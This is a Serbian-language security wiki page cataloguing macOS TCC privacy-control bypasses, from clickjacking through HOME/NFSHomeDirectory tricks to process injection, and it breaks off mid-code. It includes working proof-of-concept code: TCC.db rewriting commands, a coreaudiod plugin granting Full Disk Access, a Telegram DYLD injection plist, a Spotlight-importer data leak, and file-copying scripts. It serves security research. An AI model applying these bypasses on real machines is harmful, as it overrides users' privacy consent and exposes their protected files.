# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Zaobilaženja macOS TCC-a

{{#include ../../../../../banners/hacktricks-training.md}}

Informacije o skladištenju TCC odobrenja i pripisivanju pošiljaoca/primaoca za automatizaciju potražite u [pregledu macOS TCC-a](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Prema funkcionalnosti

### <span class="translation-source-anchor" id="write-bypass"></span>Zaobilaženje upisa

Ovo nije zaobilaženje, već jednostavno način na koji TCC funkcioniše: **Ne štiti od upisivanja**. Ako **Terminal nema pristup čitanju korisnikove fascikle Desktop, i dalje može da upisuje u nju**:

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

**Prošireni atribut `com.apple.macl`** dodaje se novoj **datoteci** kako bi se aplikaciji **koja ju je kreirala** omogućilo da je čita.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>TCC klik-džeking

Moguće je **postaviti prozor preko TCC upita** kako bi korisnik **prihvatio** to a da ne primeti. Možete pronaći PoC u [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>TCC zahtev pod proizvoljnim imenom

Napadač može da **kreira aplikacije sa bilo kojim imenom** (npr. Finder, Google Chrome...) u **`Info.plist`** i da ih navede da zatraže pristup nekoj lokaciji zaštićenoj TCC-om. Korisnik će pomisliti da je legitimna aplikacija ta koja traži ovaj pristup.\
Pored toga, moguće je **ukloniti legitimnu aplikaciju iz Dock-a i postaviti lažnu na njeno mesto**, tako da lažna aplikacija (koja može da koristi istu ikonu), kada korisnik klikne na nju, pozove legitimnu aplikaciju, zatraži TCC dozvole i pokrene zlonamerni softver, navodeći korisnika da poveruje da je legitimna aplikacija zatražila pristup.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Više informacija i PoC:


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Zaobilaženje putem SSH-a

Podrazumevano je pristup preko **SSH-a imao „Potpun pristup disku“**. Da biste to onemogućili, SSH mora biti naveden na spisku, ali isključen (uklanjanje sa spiska neće ukloniti te privilegije):<sup>[[2]](#references)</sup>

![TCC zahtev pod proizvoljnim imenom - zaobilaženje putem SSH-a: Podrazumevano je pristup preko SSH-a imao „Potpun pristup disku“. Da biste to onemogućili, SSH mora biti naveden na spisku, ali isključen (uklanjanje...](<../../../../../images/image (1077).png>)

Ovde možete pronaći primere kako su neki **zlonamerni programi uspeli da zaobiđu ovu zaštitu**:

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Imajte na umu da je sada za omogućavanje SSH-a potrebno da imate **Potpun pristup disku**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Rukovanje ekstenzijama - CVE-2022-26767

Atribut **`com.apple.macl`** dodeljuje se datotekama kako bi se određenoj aplikaciji omogućilo **da ih čita.** Ovaj atribut se postavlja kada se datoteka **prevuče\&i otpusti** preko aplikacije, ili kada korisnik **dvaput klikne** na datoteku da bi je otvorio pomoću **podrazumevane aplikacije**.

Zato bi korisnik mogao da **registruje zlonamernu aplikaciju** za rukovanje svim ekstenzijama i pozove Launch Services da **otvori** bilo koju datoteku (čime bi zlonamernoj aplikaciji bio odobren pristup za čitanje).<sup>[[23]](#references)</sup>

### iCloud

Право приступа **`com.apple.private.icloud-account-access`** омогућава комуникацију са XPC услугом **`com.apple.iCloudHelper`** , која ће **обезбедити iCloud токене**.

**iMovie** и **Garageband** су имали ово и друга права која су то омогућавала.

За више **информација** о експлоатацији за **добијање iCloud токена** помоћу тог права, погледајте предавање: [**#OBTS v5.0: „What Happens on your Mac, Stays on Apple's iCloud?!“ — Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Цурење података преко назива Darwin обавештења из Spotlight импортера

Spotlight импортер може да прочита датотеку коју му Spotlight прослеђује у повратном позиву `GetMetadataForFile`, чак и када нормалан процес без пуног приступа диску не може да је прочита. За разлику од [убризгавања кода у процес овлашћен преко TCC-а](../macos-tcc-credential-and-data-theft.md), за ово су потребни локални приступ који омогућава инсталирање импортера и одговарајући догађај индексирања у Spotlight-у. Импортер је у песковнику, али Darwin обавештења која садрже само назив могу да пренесу бајтове до слушаоца ван песковника. Ово је канал за цурење података, а не начин да се из импортера добије root приступ или произвољан приступ датотекама.<sup>[[24]](#references)</sup>

Декларишите тип циљне датотеке у одељку `CFBundleDocumentTypes` → `LSItemContentTypes` датотеке `Info.plist` импортера, а затим инсталирајте пакет у `~/Library/Spotlight/` или у `Contents/Library/Spotlight/` неке апликације. Проверите регистрацију помоћу `mdimport -L`. Одељак [Spotlight importer](../../../../macos-auto-start-locations.md#spotlight-plugins) описује смештање пакета и подударање типова датотека. Импортер прима само датотеке за које га Spotlight изабере; постојећи импортер обично има предност. На macOS 26 Tahoe, `mdimport -i` није поуздано покретао тренутно рекурзивно индексирање у тестовима о којима је извештено, док је `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` захтевао поновни увоз UTI-јева које тај импортер наводи.<sup>[[24]](#references)</sup>

Да бисте тестирали канал, покрените слушаоца ван песковника командом `notifyutil -w TEST_TEST_TEST`, а затим објавите обавештење помоћу `CFNotificationCenterGetDarwinNotifyCenter()`, са објектом `NULL` и без `userInfo`. За разлику од дистрибуираног обавештења са корисним подацима у `userInfo`, Darwin обавештење садржи само свој назив. За бинарне податке региструјте спољног слушаоца за децималне називе од `0` до `255` помоћу `notify_register_dispatch`; повежите сваку регистрацију повратног позива са вредношћу бајта. Унутар `GetMetadataForFile` прочитајте само путању `pathToFile` коју је проследио Spotlight и пошаљите сваки бајт као децимални назив обавештења:<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

Слушалац реконструише низ бајтова, уместо да сам чита датотеку заштићену механизмом TCC. Објављени PoC је преузео првих 64 бајта датотеке `knowledgeC.db` из терминала без FDA дозволе, док је SIP био омогућен на macOS-у 26. Ово је канал мале пропусности и није поуздан начин за масовно копирање: Spotlight можда неће индексирати или поново индексирати циљну датотеку, а истовремене инстанце импортера могу да испреплићу токове обавештења. Погледајте [Отклањање грешака и заобилажење macOS песковника](../../macos-sandbox/macos-sandbox-debug-and-bypass/) за друге механизме пробијања граница песковника.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / аутоматизација

Апликација са дозволом **`kTCCServiceAppleEvents`** моћи ће да **управља другим апликацијама**. То значи да би могла да **злоупотреби дозволе додељене другим апликацијама**.<sup>[[2]](#references)</sup>

Више информација о AppleScript-овима потражите на:


{{#ref}}
macos-apple-scripts.md
{{#endref}}

На пример, ако апликација има **дозволу за аутоматизацију над `iTerm`**, рецимо у овом примеру **`Terminal`** има приступ iTerm-у:

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Над iTerm-ом

Терминал, који нема FDA, може да позове iTerm, који га има, и да га користи за извршавање радњи:

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Над Finder-ом

Или, ако апликација има приступ Finder-у, може да покрене скрипту као што је ова:

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Понашање апликације

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Кориснички демон **tccd** је користио променљиву окружења **`HOME`** **env** за приступ TCC бази података корисника на локацији: **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Према [овој објави на Stack Exchange-у](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) и пошто се TCC демон покреће преко `launchd` у домену тренутног корисника, могуће је **контролисати све променљиве окружења** које му се прослеђују.<sup>[[19]](#references)</sup>\
Стога би **нападач могао да подеси променљиву окружења `$HOME`** у **`launchctl`** тако да показује на **контролисани** **директоријум**, **поново покрене** демон **TCC** , а затим **непосредно измени TCC базу података** како би себи доделио **сва доступна TCC права** , а да од крајњег корисника никада не затражи дозволу.<sup>[[1]](#references)</sup>\
PoC:

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### <span class="translation-source-anchor" id="cve-2021-30761---notes"></span>CVE-2021-30761 - Белешке

Апликација Белешке имала је приступ локацијама заштићеним TCC-ом, али је новонастала белешка била **сачувана на незаштићеној локацији**. Зато је нападач могао да затражи од апликације Белешке да копира заштићену датотеку у белешку, а затим да приступи добијеним подацима са незаштићене локације:

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="cve-2021-30782---translocation"></span>CVE-2021-30782 - Транслокација

Бинарни фајл `/usr/libexec/lsd` са библиотеком `libsecurity_translocate` имао је право `com.apple.private.nullfs_allow`, које му је омогућавало да креира **nullfs** монтирање, као и право `com.apple.private.tcc.allow` са **`kTCCServiceSystemPolicyAllFiles`** за приступ свим датотекама.

Било је могуће додати атрибут карантина директоријуму „Library“, позвати XPC услугу **`com.apple.security.translocation`** , након чега би се Library пресликао на **`$TMPDIR/AppTranslocation/d/d/Library`** , где је било могуће **приступити** свим документима унутар директоријума Library.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Трка у приступу FileProvider симболичкој вези

Апликације које препуштају операције над датотекама **привилегованом помоћном процесу** (овде **`fileproviderd`** / `Files.app`) копирају или премештају ставке **у име корисника**, па се копирање обавља са привилегијама помоћног процеса, а не позиваоца.

Jamf Threat Labs је показао да је могуће изазвати **трку** при провери симболичке везе која се обавља пре операције: уместо постављања симболичке везе на **последњу** компоненту путање (која се проверава), нападач замењује **посреднички** директоријум у путањи **након што је копирање већ започело**. Привилеговани помоћни процес затим прати везу под контролом нападача и чита/уписује у локације заштићене TCC-ом **а да никада не прикаже захтев за дозволу**.<sup>[[5]](#references)</sup>

Директоријуми који **нису** заштићени насумичним UUID-ом у својој путањи (на пример `~/Library/Mobile Documents/com~apple~CloudDocs`) најлакше су мете, јер нападач може да предвиди целу путању и изазове трку.

> [!TIP]
> Ovo je generički obrazac na koji treba obratiti pažnju: **svaki privilegovani proces koji više puta razrešava putanju** (provera pa upotreba ili kada `rename()`/`copyfile()` zasebno razrešavaju izvornu i odredišnu putanju) može biti napadnut zamenom direktorijuma usred putanje. Ovaj propust zaista zatvaraju samo `O_NOFOLLOW_ANY`, `openat()` nad već otvorenim deskriptorom direktorijuma ili `realpath()` + ponovna validacija.

Više informacija u [**izveštaju Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` može da se izgradi sa opcijom `SQLITE_ENABLE_SQLLOG`, koja dodaje mehanizam za beleženje kojim upravljaju promenljive okruženja ([izvorni `test_sqllog.c`](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)):<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – za **svaku otvorenu bazu podataka**, **kopija datoteke baze podataka** i dnevnik SQL naredbi upisuju se u `path` (direktorijum mora već da postoji).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – pravi **novu kopiju svaki put** kada se baza podataka otvori/priključi, umesto da ponovo koristi postojeću.
- **`SQLITE_SQLLOG_CONDITIONAL`** – beleži vezu samo ako postoji datoteka `<database>-sqllog` pored glavne baze podataka.

Ako možete da ubacite ovu promenljivu u proces koji ima **FDA** i otvara SQLite baze podataka, on će bez problema **kopirati te zaštićene baze podataka** u direktorijum koji kontrolišete. Pošto se ime odredišne datoteke izvodi iz podataka koje kontroliše napadač, **simbolička veza postavljena na odredište** pretvara isti mehanizam u **upis u proizvoljnu datoteku** s privilegijama ciljnog procesa.

### **SQLITE_AUTO_TRACE**

Ako je postavljena promenljiva okruženja **`SQLITE_AUTO_TRACE`** , biblioteka **`libsqlite3.dylib`** počeće da **beleži** sve SQL upite. Mnoge aplikacije su koristile ovu biblioteku, pa je bilo moguće beležiti sve njihove SQLite upite.<sup>[[22]](#references)</sup>

Nekoliko Appleovih aplikacija koristilo je ovu biblioteku za pristup informacijama zaštićenim mehanizmom TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Potraga za upisima u datoteke pokrenutim promenljivama okruženja

Dva prethodna primera predstavljaju slučajeve iste opšte tehnike, pa vredi potražiti još takvih: **okviri učitani u aplikacije s TCC privilegijama često izlažu promenljive okruženja za otklanjanje grešaka/evidentiranje zbog kojih proces pravi datoteku na putanji koju zada pozivalac**.

Postupak za njihovo pronalaženje:

1. Izaberite cilj sa FDA ili nekom drugom vrednom TCC dozvolom (`Music`, `TV`, `Terminal`, MDM agenti...) i navedite okvire s kojima je povezan (`otool -L`, `vmmap`).
2. Pretražite te okvire i pronađite nizove `getenv`: `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Postavite kandidatske promenljive pomoću `launchctl setenv NAME /path/you/control`, pokrenite aplikaciju i pratite šta radi u sistemu datoteka pomoću `fs_usage -w -f filesys <pid>` ili `sudo fs_usage | grep <path>`.
4. Ako proces **napravi ili preimenuje** datoteku u vašem direktorijumu, imate mehanizam za upis: usmerite odredište na simboličku vezu (ili trkom zamenite posredni direktorijum, kao u gore navedenom CVE-2024-44131) da biste ga preusmerili na `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Ovo ograničavaju dve stvari. Prvo, **promenljive `DYLD_*` ignorišu se kod binarnih datoteka sa ojačanim režimom rada** , osim ako aplikacija sadrži [`com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) pravo ("logička vrednost koja označava da li na aplikaciju mogu da utiču promenljive okruženja dinamičkog povezivača, koje se mogu koristiti za ubacivanje koda u proces aplikacije") — pogledajte i [Notarizacija: ojačani režim rada](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Drugo, Apple uklanja pojedinačne promenljive za otklanjanje grešaka u okvirima čim budu prijavljene, tako da promenljiva koja je radila u jednom izdanju macOS-a često više ne postoji u sledećem. Ako neka aplikacija neprimetno odbije da se pokrene nakon što je podesite, smatrajte da je ta promenljiva već filtrirana.<sup>[[7]](#references)[[8]](#references)</sup>

Pogledajte [macOS Dyld Hijacking & DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) za ekvivalentan trik s promenljivama linkera.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Apple-ова удаљена радна површина

Kao root korisnik možete da omogućite ovu uslugu, a **ARD agent će imati pun pristup disku** , što bi korisnik zatim mogao da zloupotrebi kako bi naterao agenta da kopira novu **TCC korisničku bazu podataka**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Preko **NFSHomeDirectory**

TCC koristi bazu podataka u korisnikovoj HOME fascikli da bi kontrolisao pristup resursima specifičnim za korisnika, koja se nalazi u **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Zato, ako korisnik uspe da ponovo pokrene TCC pomoću promenljive okruženja $HOME koja upućuje na **drugu fasciklu**, može da napravi novu TCC bazu podataka u **/Library/Application Support/com.apple.TCC/TCC.db** i prevari TCC da bilo kojoj aplikaciji dodeli bilo koju TCC dozvolu.

> [!TIP]
> Imajte na umu da Apple koristi postavku sačuvanu u korisničkom profilu, u atributu **`NFSHomeDirectory`** , kao **vrednost promenljive `$HOME`**, pa ako kompromitujete aplikaciju koja ima dozvolu da izmeni ovu vrednost (**`kTCCServiceSystemPolicySysAdminFiles`**), možete **pretvoriti** ovu opciju u oružje za zaobilaženje TCC-a.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 – Uslužni program za direktorijume](#cve-2020-27937-directory-utility-1)

### <span class="translation-source-anchor" id="cve-2021-30970---powerdir"></span>CVE-2021-30970 – Powerdir

**Prvi POC** koristi [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) i [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) za izmenu korisnikove **HOME** fascikle.

1. Nabavite _csreq_ blob za ciljnu aplikaciju.
2. Postavite lažnu datoteku _TCC.db_ sa potrebnim pristupom i blobom _csreq_ .
3. Izvezite korisnikov zapis u Directory Services pomoću [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Izmenite zapis u Directory Services da biste promenili korisnikov matični direktorijum.
5. Uvezite izmenjeni zapis u Directory Services pomoću [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Zaustavite korisnikov _tccd_ i ponovo pokrenite proces.

Drugi POC koristio je **`/usr/libexec/configd`** , koji je imao `com.apple.private.tcc.allow` sa vrednošću `kTCCServiceSystemPolicySysAdminFiles`.\
Bilo je moguće pokrenuti **`configd`** sa opcijom **`-t`** , čime je napadač mogao da navede **prilagođeni paket koji će se učitati**. Zato eksploatacija **zamenjuje** metod **`dsexport`** i **`dsimport`** za promenu korisnikovog matičnog direktorijuma ubrizgavanjem koda u **`configd`**.

Za više informacija pogledajte [**izvorni izveštaj**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Ubrizgavanjem u proces

Postoje različite tehnike za ubacivanje koda u proces i zloupotrebu njegovih TCC privilegija:


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

Štaviše, najčešći način ubrizgavanja u proces radi zaobilaženja TCC-a jeste putem **dodataka (učitavanje biblioteke)**.\
Dodaci su dodatni kod, obično u obliku biblioteka ili plist datoteka, koji **učitava glavna aplikacija** i koji se izvršava u njenom kontekstu. Prema tome, ako je glavna aplikacija imala pristup datotekama ograničenim TCC-om (putem odobrenih dozvola ili prava), **imaće ga i prilagođeni kod**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 — Uslužni program za direktorijume

Aplikacija `/System/Library/CoreServices/Applications/Directory Utility.app` imala je pravo **`kTCCServiceSystemPolicySysAdminFiles`**, učitavala dodatke sa ekstenzijom **`.daplug`** i **nije imala zaštitu Hardened Runtime** .

Da bi se ovaj CVE iskoristio, **`NFSHomeDirectory`** se **menja** (zloupotrebom prethodno navedenog prava) kako bi se **preuzela kontrola nad korisnikovom TCC bazom podataka** i zaobišao TCC.

Za više informacija pogledajte [**izvorni izveštaj**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2020-29621---coreaudiod"></span>CVE-2020-29621 — Coreaudiod

Binarna datoteka **`/usr/sbin/coreaudiod`** imala je prava `com.apple.security.cs.disable-library-validation` i `com.apple.private.tcc.manager`. Prvo pravo **omogućava ubrizgavanje koda** , a drugo joj daje pristup za **upravljanje TCC-om**.

Ova binarna datoteka omogućavala je učitavanje **dodataka trećih strana** iz fascikle `/Library/Audio/Plug-Ins/HAL`. Zato je bilo moguće **učitati dodatak i zloupotrebiti TCC dozvole** pomoću ovog PoC-a:<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Za više informacija pogledajte [**izvorni izveštaj**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Dodaci sloja apstrakcije uređaja (DAL)

Sistemske aplikacije koje otvaraju tok kamere putem Core Media I/O (aplikacije sa pravom **`kTCCServiceCamera`**) učitavaju ove dodatke **u okviru procesa** , koji se nalaze u `/Library/CoreMediaIO/Plug-Ins/DAL` (nisu ograničeni SIP-om).

Dovoljno je da se tu smesti biblioteka sa uobičajenim **konstruktorom** da bi se **ubrizgao kod**.

Nekoliko Apple aplikacija bilo je ranjivo na ovo.

### Firefox

Aplikacija Firefox imala je prava `com.apple.security.cs.disable-library-validation` i `com.apple.security.cs.allow-dyld-environment-variables`:<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Za više informacija o tome kako ovo lako iskoristiti, [**pogledajte izvorni izveštaj**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Binarna datoteka `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` imala je prava **`com.apple.private.tcc.allow`** i **`com.apple.security.get-task-allow`**, koja su omogućavala ubrizgavanje koda u proces i korišćenje TCC privilegija.

### CVE-2023-26818 - Telegram

Telegram je imao ovlašćenja **`com.apple.security.cs.allow-dyld-environment-variables`** i **`com.apple.security.cs.disable-library-validation`**, pa je bilo moguće zloupotrebiti ga da bi se **pristupilo njegovim dozvolama** , na primer za snimanje kamerom. Možete [**pronaći sadržaj u detaljnom izveštaju**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Imajte na umu da je, za učitavanje biblioteke pomoću promenljive okruženja, napravljen **prilagođeni plist** za ubacivanje te biblioteke, a **`launchctl`** je korišćen za njeno pokretanje:<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Pozivanjem komande open

Moguće je pozvati **`open`** čak i dok je sistem u sandboxu

### <span class="translation-source-anchor" id="terminal-scripts"></span>Terminal skripte

Prilično je uobičajeno da se Terminalu dodeli **potpun pristup disku (FDA)**, barem na računarima koje koriste tehnički potkovani ljudi. Moguće je i pokretati **`.terminal`** skripte pomoću njega.

**`.terminal`** skripte su plist datoteke poput ove, sa komandom za izvršavanje u ključu **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Aplikacija bi mogla da upiše terminal skriptu na lokaciju kao što je /tmp i da je pokrene komandom poput ove:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Montiranjem

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - zaobilaženje TCC-a i eskalacija privilegija pomoću mount_apfs

**Svaki korisnik** (čak i korisnici bez privilegija) može da napravi i montira snimak Time Machine-a, a zatim da **pristupi SVIM datotekama** u tom snimku.\
**Jedina potrebna privilegija** je da aplikacija koja se koristi (kao što je `Terminal`) ima **potpun pristup disku** (FDA) (`kTCCServiceSystemPolicyAllfiles`), koji mora da odobri administrator.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Детаљније објашњење може се [**пронаћи у оригиналном извештају**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 i CVE-2021-30808 - montiranje preko TCC datoteke

Čak i ako je TCC DB datoteka zaštićena, bilo je moguće **montirati novu TCC.db datoteku preko direktorijuma** :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

